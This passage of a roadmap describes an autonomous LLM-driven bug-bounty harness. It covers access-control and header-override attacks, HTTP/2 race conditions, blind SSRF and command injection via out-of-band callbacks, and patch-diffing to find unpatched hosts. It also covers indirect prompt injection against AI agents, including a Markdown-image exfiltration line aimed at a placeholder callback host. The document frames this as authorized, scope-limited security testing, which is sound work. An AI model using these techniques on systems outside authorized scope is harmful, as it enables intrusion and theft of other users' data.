     - **HTTP Method / Header Overrides** (`GET`↔`POST`↔`PUT`↔`PATCH`, `X-Original-URL`, `X-HTTP-Method-Override`, path normalization `/api/v1/..;/admin`)
     - **Mass Assignment & Parameter Pollution** (injecting discovered schema fields like `role`, `tier`, `plan`, `subscription_status`, `is_admin`, `tenant_id` into captured JSON bodies + read-back verification).
   - Uses a **smart semantic diff oracle** (strips volatile timestamps/nonces, compares structural JSON keys + sensitive owner PII canary strings from Account A) to eliminate false positives.
2. **Interactive HTTP Repeater & Sandboxed Python PoC Runner (`harness/tools/http_repeater.py`):**
   - Gives the LLM orchestrator and specialist workers two native precision tools:
     - `http_replay`: Send any tailored HTTP/1.1 or HTTP/2 request (referencing a captured traffic ID as template, overriding method/path/headers/cookies/JSON/query, routed through `ScopeGuard` + per-program RPS limiter) and return structured status, headers, timing, and body diff.
     - `poc_sandbox_exec`: Execute a short, scope-checked Python exploit/verification script inside an isolated subprocess/container (strictly restricted to in-scope hosts via proxy/ScopeGuard, zero destructive verbs unless explicitly permitted) so the AI can iterate complex multi-step exploits (token decoding, crypto/JWT forging, multi-step state machine transitions, GraphQL batching).
3. **HTTP/2 Single-Packet Race Condition Engine (`harness/tools/race_engine.py`):**
   - Implements PortSwigger's HTTP/2 single-packet multiplexing technique (using `h2` / raw TLS socket framing: send all headers + body minus final 1 byte, then flush final DATA frames in one TCP packet) against high-value state-changing endpoints (coupons, referrals, credits, invites, tier upgrades, password resets, voting/limits).
   - Verifies race success by comparing before/after account state (e.g., balance/coupon usage count > 1).

**Exit Gate:** `bounties-hunter` autonomously discovers and proves BOLA/IDOR, BFLA, Mass Assignment, JWT manipulation, and Race Condition vulnerabilities on **OWASP crAPI** with **0 false positives**.

---

### Phase 4: Blind Vulnerability Vision (`Interactsh` OAST) + White-Box / Patch-Diffing Engine — *Week 4*
**Why fifth:** Covers the two highest-dollar technical bug classes beyond BOLA: **Blind SSRF/XXE/RCE** and **White-Box / N-Day Source Exploits**.

**Concrete Deliverables:**
1. **Out-of-Band Application Security Testing (`Interactsh` Daemon — `harness/tools/oast_daemon.py`):**
   - Install `interactsh-client` into `~/.tools/bin/` (and allow optional self-hosted `interactsh-server` if desired).
   - Maintain a mission-scoped OAST session generating unique correlation tokens (`<tag>.<oast_domain>`) linked back to `(hypothesis_id, endpoint, parameter, payload_type)`.
   - Automatically test URL/webhook/avatar/PDF-export/XML/header (`Host`, `X-Forwarded-Host`, `Referer`, `Forwarded`) parameters for **Blind SSRF, Blind XXE, Blind SSTI, Blind SQLi/DNS exfil, and Blind Command Injection**.
   - When a DNS/HTTP callback arrives, automatically escalate to **Safe Impact Verification** (e.g., verifying internal redirect/cloud metadata reachability without exfiltrating real secrets) and promote to `TIER_A`.
2. **Automated White-Box & Patch-Diffing Pipeline (`harness/tools/patch_diff_hunter.py`):**
   - Extends `deep_profiler.py` (from PR #27):
     - When `deep_profiler` detects a specific open-source stack & version (e.g., `Synapse 1.x`, `WordPress plugin X v2.3.1`, `Next.js 14.x`, `Keycloak`, `Grafana`, `Metabase`, `Strapi`), automatically fetches recent security commits / GitHub Security Advisories (GHSA) / OSV details for versions *newer* than the target!
     - Feeds the security patch diff into `qwen3.8` to synthesize a **safe, non-destructive verification probe** that confirms whether the target instance is actually unpatched and exploitable.
   - Adds a dedicated **White-Box OSS Bounty Mode** (`/hunt-repo <git_url> [live_url]`):
     - Clones the target repository (e.g., WordPress plugin for Patchstack, AI repo for Huntr, open-source component of a bounty target like mSzyfr/Element/Synapse).
     - Runs **Semgrep + Vulnhuntr + Shannon** in parallel across the codebase to find reachable auth bypasses, SQLi, SSRF, RCE, deserialization, and path traversal, then verifies against a local Docker spin-up or authorized staging target.

**Exit Gate:** Automatically detects and proves Blind SSRF on `crAPI` via `Interactsh`, and demonstrates end-to-end white-box exploit discovery + live PoC verification on a local vulnerable OSS app using **Shannon + Vulnhuntr + patch-diffing**.

---

### Phase 5: Attack Knowledge Graph, Executable Blueprint Engine, Parallel DAG Swarm & Independent Verifier — *Week 5*
**Why sixth:** Now that every sensor, sub-harness, and precision assessment primitive works, upgrade the brain from a single sequential loop into an **XBOW/Strix-class multi-agent DAG orchestrator** that uses our 128 GB RAM / dual-`qwen3.8` rig to execute pre-engineered blueprints in parallel and **connect weak signals into high-value chains**.

**Concrete Deliverables:**
1. **Persistent Attack Knowledge Graph & Composition Registry (`harness/core/attack_graph.py`, `harness/core/composition_registry.py`):**
   - Structured SQLite graph tables (`graph_nodes`, `graph_edges`) storing typed facts discovered by *any* tool or sub-harness:
     - Nodes: `Host`, `OriginIP`, `Endpoint`, `Parameter`, `Session/Role`, `ObjectID`, `TechVersion`, `CVE`, `Secret`, `WeakSignal`, `Vulnerability`.
     - Edges: `RESOLVES_TO`, `EXPOSES`, `REQUIRES_AUTH`, `RETURNS_ID`, `TAKES_PARAM`, `LEAKS`, `CHAINS_INTO`.
   - Every tool and sub-harness declares typed input/output contracts so **discoveries from Tool A automatically become structured inputs to Tool B and Sub-Harness C**.
2. **Structured Assessment Blueprints & Multi-Stage Chain Library (`playbooks/blueprints/*.yaml`, `playbooks/chains/*.yaml`):**
   - Author machine-readable blueprint specs for every high-ROI attack class in the UI **Attack Types** tab: exact `trigger_conditions`, ordered `pipeline_stages` (tool + input bindings + escalation tiers), deterministic `verification_oracle`, and `chain_exits`.
   - Author the 6+ **Multi-Stage Chain Templates** (Frontend-to-Authorization, Edge-to-Internal, Stack-to-White-Box, Identity/Session, State-Machine/Concurrency, OOB/Agentic) so the hunter executes rigorous multi-step sequences instead of improvising.
3. **Parallel DAG Scheduler & Short-Lived Specialist Workers (`harness/core/dag_scheduler.py` — Dual-`qwen3.8`, up to 4 Concurrent Slots):**
   - Replace the monolithic 120-step single-context loop with a **Coordinator + DAG Scheduler + Short-Lived Specialist Workers** (each worker gets a clean, focused context window for 5–15 turns to eliminate context drift and confirmation bias):
     - **Lane 1 (`qwen3.8` #1, slot 1):** Recon, Playwright Crawler & JS/SourceMap Reverse Engineering.
     - **Lane 2 (`qwen3.8` #1, slot 2):** Dual-Account Auth / BOLA / BFLA / Business-Logic & Race Conditions.
     - **Lane 3 (`qwen3.8` #2, slot 1):** Schema Fuzzing, OAST Blind Callbacks & Interactive HTTP Repeater.
     - **Lane 4 (`qwen3.8` #2, slot 2):** Secondary Harnesses (`Strix` / `Shannon` / `HexStrike` / `Vulnhuntr`) & Cross-Graph Chain Synthesis.
   - Dedicated **Chaining Pass** after every wave: Coordinator queries the Attack Graph for combinable `WeakSignal` nodes and automatically schedules the matching **Multi-Stage Chain Blueprint** to verify the full high-severity path.
4. **Independent Adversarial PoC Verifier (`harness/core/poc_verifier.py`):**
   - Implements the strict **"No Reproducible PoC, No Report"** rule:
     - Any candidate finding must include a standalone, reproducible PoC (raw HTTP transcript / `curl` / Python script).
     - A **fresh, skeptical verifier worker** (zero shared chat history with the finder!) replays the PoC cleanly, checks **differential proof** (baseline vs test, authorized vs unauthorized, Account A vs B), verifies it is NOT a soft-404 / generic error / out-of-scope asset / excluded class in `BP-XXXX.md`, and assigns a realistic CVSS + **Bounty Qualification Score (0–100)**.
     - Only findings that pass independent replay are promoted to `TIER_A` and written into `reports/REP-XXXX.md` in the GitHub vault!
5. **Per-Program Policy & Rate-Limit Enforcer (`harness/policy/rate_and_rules.py`):**
   - Parses exact rate limits (`max_rps`, e.g., Allegro = `5 req/s`), required custom headers (`X-Bug-Bounty`, `User-Agent`), staging-only restrictions, and "no noisy scanners" flags directly from `BP-XXXX.md`.
   - Enforces a global token-bucket RPS limiter across **all** native tools, `http_repeater`, Playwright, `mitmproxy`, and sub-harnesses so `bounties-hunter` **never** gets banned or disqualified from a bounty program.

**Exit Gate:** Full benchmark run (`harness bench --suite full`) achieves **≥65% exploit capture rate** across `crAPI`, `Juice Shop`, and 15+ `XBOW` challenges with **0% false positives**, and automatically demonstrates at least 2 multi-step chained exploits.

---

### Phase 6: High-Growth Specialized Modules — AI/Agentic Targets (OWASP ASI01–ASI10) & Deep Auth Protocols — *Week 6*
**Why seventh:** Once core web/API/OSS exploitation is rock-solid, unlock the fastest-growing, lowest-competition bounty categories of 2026.

**Concrete Deliverables:**
1. **AI / LLM & Agentic Security Assessment Module (`harness/tools/ai_agent_probe.py`):**
   - Auto-triggers whenever Phase-0 profiling detects an AI chat endpoint, RAG upload/ingestion flow, copilot widget, or MCP/tool-calling API.
   - Tests high-payout, **impact-driven** vectors (NOT harmless jailbreaks!):
     - **Indirect Prompt Injection (ASI01):** Injecting harmless canary directives via uploaded docs/profiles/tickets/web pages to test whether the target agent can be steered into leaking other users' context or calling unauthorized tools.
     - **Tool Misuse & SSRF/XSS via Agent Output (ASI02 / ASI05):** Testing whether agent-rendered Markdown/HTML causes stored XSS (`![x](https://<oast>/?leak=...)` image exfiltration!), or whether agent URL-fetch/search tools can hit internal IPs / `Interactsh` OAST endpoints.
     - **Cross-Tenant RAG / Memory Leakage (ASI03 / ASI06):** Testing whether Account B's prompts retrieve documents or embeddings belonging to Account A.
2. **Deep Auth Protocol Module (`harness/tools/auth_protocols.py`):**
   - **OAuth2 / OIDC:** `redirect_uri` bypasses (path traversal, subdomain/prefix matching, open redirect chaining), missing `state`/PKCE CSRF, token leakage via Referer, scope escalation.
   - **GraphQL Deep Suite:** Introspection/field-suggestion reconstruction when introspection is disabled (`clairvoyance`-style), batching/aliasing brute-force & rate-limit bypass, nested object authorization traversal (IDOR inside nested resolvers).
   - **Cache Poisoning & Request Smuggling (safe detection):** Unkeyed headers (`X-Forwarded-Host`, `X-Original-URL`) + Web Cache Deception (caching `/account/profile.css` containing victim PII).

**Exit Gate:** Verified end-to-end against local OAuth/GraphQL/RAG test labs + `Interactsh` Markdown-image exfiltration oracle.

---

### Phase 7: Continuous Freshness & Change-Detection Watcher (Beating Duplicates) — *Week 7+*
**Why last:** In public bug bounties, **speed to newly deployed code** is the difference between a $3,000 payout and a $0 "Duplicate" closure.

**Concrete Deliverables:**
1. **Continuous Asset & JS-Diff Monitor (`harness/tools/surface_watcher.py`):**
   - Lightweight scheduled daemon (runs low-noise passive checks every 6–24 hours for tracked `BP-XXXX.md` programs in the vault):
     - Polls CT logs (`crt.sh` / `subfinder`) for **brand-new subdomains** (staging, canary, beta, new microservices).
     - Fetches tracked SPA entrypoints and hashes JS bundle URLs + extracted API routes; diffs against the previous snapshot stored in the vault profile!
     - Monitors new program launches / scope expansions on public directories (Intigriti, YesWeHack, HackerOne, CERT Polska, Patchstack).
2. **Delta-Triggered Precision Hunts:**
   - When a new subdomain or **3+ new API routes / JS chunks** appear, alerts the operator in the UI ("New surface detected on `BP-0007`: 4 new `/api/v3/billing/*` endpoints") and offers one-click targeted hunting focused **strictly on the newly added delta** — attacking code hours after developers push it, before thousands of other hunters notice.

---

## 5. Practical Target-Selection Strategy (How to Start Earning Fastest)

Even a world-class harness yields poor ROI if pointed at the wrong targets. Combine the technical roadmap above with this **Target Portfolio Strategy**:

| Priority Tier | Target Category | Why `bounties-hunter` Has an Unfair Advantage Here | Example Destinations (from `docs/plans/security_bounty_portals.md`) |
| :--- | :--- | :--- | :--- |
| **Tier 1 (Start Here)** | **Open-Source / White-Box Cash Bounties** | Source code + **Shannon + Vulnhuntr + Semgrep + Patch-Diff + local `qwen3.8`** = 10x higher hit rate than black-box scanning, zero WAF headaches, deterministic local PoCs. | **Patchstack** (WordPress plugins/themes), **Huntr** (AI/ML OSS), **CERT Polska `hack.cert.pl`** OSS components (e.g., Matrix/Synapse/Element for mSzyfr), **GitHub / OSS programs** on HackerOne/YesWeHack. |
| **Tier 2** | **Authenticated Mid-Size European SaaS / E-Commerce (with 2 Real Test Accounts)** | Human-assisted 30-second login + **Playwright + `mitmproxy` + Autorize BOLA/BFLA + HTTP/2 Races** skips 95% of automated scanner competition. | **Intigriti** & **YesWeHack** European public/private programs (e.g., Allegro staging, Decathlon, Doctolib, vidaXL, MediaMarktSaturn, BlaBlaCar, Swiss/DE/FR mid-market programs). |
| **Tier 3** | **AI / LLM-Enabled Products & Agentic Apps** | Rapidly expanding scopes, immature defenses, low duplicate density compared to classic XSS. | **YesWeHack / Intigriti / HackerOne AI scopes**, **0DIN**, **Google AI VRP**, **Huntr**. |
| **Tier 4 (After Phase 7)** | **Freshly Deployed Subdomains & JS Deltas on Wide-Scope Programs** | **Surface Watcher** catches new staging/API endpoints within hours of release, winning the race against duplicates. | Wide-scope wildcard (`*.target.com`) programs across HackerOne, Bugcrowd, Intigriti, YesWeHack. |

---

## 6. Summary Scorecard: Before vs. After Roadmap

| Capability | Current State (PR #27) | After Phases 0–7 |
| :--- | :--- | :--- |
| **Visibility into Modern SPAs** | Stateless CLI scraping of root URLs | Playwright SPA crawler + `mitmproxy` full XHR/GraphQL/WS capture + JS/SourceMap reverse engineering |
| **Secondary AI Harnesses** | `strix` venv empty; `shannon`/`hexstrike`/`vulnhuntr` unbridged | All 5 harnesses genuinely installed, local-`qwen3.8`-routed, lifecycle-managed, and feeding one shared graph |
| **Auth & Business Logic Testing** | Blind `/api/auth/login` guessing | Assisted human login (CAPTCHA/2FA-safe) + Account A/B session vault + Autorize BOLA/BFLA matrix + HTTP/2 race engine |
| **Exploit Crafting** | Rigid CLI tool selection only | Interactive HTTP Repeater + Sandboxed Python PoC runner + `Interactsh` OOB callbacks |
| **Connecting the Dots** | Single sequential loop (context drift) | Persistent Attack Knowledge Graph + 4 parallel specialist workers (dual `qwen3.8`) + explicit chain synthesis |
| **False Positive Control** | Regex/parser patches | Independent adversarial PoC replay verifier ("No Reproducible Exploit, No Report") + `BP-XXXX.md` rubric check |
| **Program Policy Safety** | Prompt-only compliance | Hard per-program RPS token bucket, custom headers, and quiet precision mode enforced in code |
| **Empirical Validation** | Guesswork on live targets | Automated `harness bench` against crAPI, Juice Shop & XBOW challenges with tracked `scoreboard.tsv` |

---

## 7. Recommended Immediate Next Step

1. Merge open **PR #27** (`feat/deep-profiler-qa-fix-and-attack-catalog`) into `main`.
2. Start **Phase 0 + Phase 1** on a fresh branch:
   - Stand up the local `crAPI` + `Juice Shop` + `XBOW` benchmark suite and record the honest Day-0 baseline score.
   - Fix `~/.tools/venvs/strix`, wire real control planes for `shannon`, `hexstrike_ai`, `vulnhuntr`, `jwt_tool`, and `schemathesis`, and fix `HostDoctor` so empty venvs never show as `READY`.
3. Immediately follow with **Phase 2 (Playwright + `mitmproxy` + JS/SourceMap Reverse Engineer)** and **Phase 3 (Autorize BOLA/BFLA + HTTP Repeater + Python PoC Sandbox + HTTP/2 Races)** — those two phases together will produce the single largest leap from "looks cool" to "actually finds real, payable bugs".
